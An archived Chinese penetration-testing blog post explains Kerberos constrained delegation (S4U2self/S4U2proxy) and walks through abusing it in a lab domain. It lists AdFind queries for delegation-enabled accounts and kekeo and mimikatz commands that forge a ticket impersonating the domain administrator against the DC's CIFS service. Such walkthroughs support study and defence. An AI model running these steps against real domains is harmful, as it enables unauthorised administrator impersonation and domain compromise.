---
title: Kerberos协议之约束委派 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/kerberos-constrained-delegation
published_at: '2020-12-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: 概述 因为非约束委派的不安全性，约束委派应运而生。在2003之后微软引入了非约束委派，对Kerberos引入S4U，包含了两个子协议S4U2self、S4U2proxy。
license: 版权归原作者所有
content_hash: sha256:c32139dfc92da0a23cddef56cfac122f0a5575c54222899a6ef314c817a49455
---

> **原文标题**：Kerberos协议之约束委派 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/kerberos-constrained-delegation>
> **发布日期**：2020-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Kerberos协议之约束委派

概述 因为非约束委派的不安全性，约束委派应运而生。在2003之后微软引入了非约束委派，对Kerberos引入S4U，包含了两个子协议S4U2self、S4U2proxy。

Y4er2020年12月12日2 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[概述](#概述)[利用](#利用)[参考](#参考)

上文说到非约束委派，本文来说约束委派。

## 概述

因为非约束委派的不安全性，约束委派应运而生。在2003之后微软引入了非约束委派，对Kerberos引入S4U，包含了两个子协议S4U2self、S4U2proxy。S4U2self可以代表自身请求针对其自身的Kerberos服务票据(ST)，S4U2proxy可以以用户的名义请求其它服务的ST，约束委派就是限制了S4U2proxy扩展的范围。

![image.png](./images/01.webp)

具体过程是收到用户的请求之后，首先代表用户获得针对服务自身的可转发的kerberos服务票据(S4U2SELF)，拿着这个票据向KDC请求访问特定服务的**可转发的TGS**(S4U2PROXY)，并且代表用户访问特定服务，而且只能访问该特定服务。

来看下实际的利用

## 利用

先配置约束委派环境。新建一个sql用户，并且加上spn表示其为服务用户。

```
setspn -A MSSQLSvc/DM.test.local:1433 sql
```

![image.png](./images/02.webp)

加上spn之后委派的选项卡才会出现，因为只有服务账户和计算机账户才可以被委派。

在这里配置上dc的cifs可以被sql用户所委派。需要注意的是**使用任何身份验证协议**。

![image.png](./images/03.webp)

查找约束委派的用户

```
AdFind.exe -b dc=test,dc=local -f "(&(samAccountType=805306368)(msds-allowedtodelegateto=*))" -dn
```

![image.png](./images/04.webp)

查找约束委派的主机

```
(&(samAccountType=805306369)(msds-allowedtodelegateto=*))
```

约束委派需要知道sql服务账户的密码或hash，此时在DM机器中使用kekeo申请tgt。

```
tgt::ask /user:sql /domain:test.local /password:test123!@#
```

![image.png](./images/05.webp)

使用该tgt通过s4u伪造`administrator@test.local`去访问dc的cifs服务。

```
tgs::s4u /tgt:TGT_sql@TEST.LOCAL_krbtgt~test.local@TEST.LOCAL.kirbi /user:administrator /service:cifs/dc.test.local
```

![image.png](./images/06.png)

生成了两个tgs

![image.png](./images/07.png)

通过mimikatz使用cifs的tgs票据进行ptt

![image.png](./images/08.webp)

实战中的利用需要知道配置了委派用户的密码或hash。

## 参考

1. <https://xz.aliyun.com/t/7217>
2. <https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/1fb9caca-449f-4183-8f7a-1a5fc7e7290a>
3. <https://daiker.gitbook.io/windows-protocol/kerberos/2>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Linux PAM后门：窃取ssh密码及自定义密码登录**](/posts/linux-backdoor-pam/)

[下一篇 →**Kerberos协议之非约束委派**](/posts/kerberos-unconstrained-delegation/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)
